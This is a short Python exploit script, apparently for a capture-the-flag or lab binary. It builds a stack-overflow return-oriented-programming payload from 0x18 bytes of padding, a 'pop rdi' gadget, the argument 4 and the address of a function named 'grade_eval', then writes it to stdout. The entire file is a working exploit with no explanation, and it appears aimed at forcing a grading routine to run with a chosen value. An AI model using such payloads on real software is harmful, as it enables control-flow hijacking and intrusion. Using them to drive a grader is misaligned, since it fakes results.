import sys, struct
p64 = lambda x: struct.pack("<Q", x)

offset      = 0x18
pop_rdi     = 0x0000000000401a33
grade_eval  = 0x0000000000401978

payload  = b"A" * offset
payload += p64(pop_rdi)
payload += p64(4)
payload += p64(grade_eval)[:-1]   

assert b'\n' not in payload
sys.stdout.buffer.write(payload + b'\n')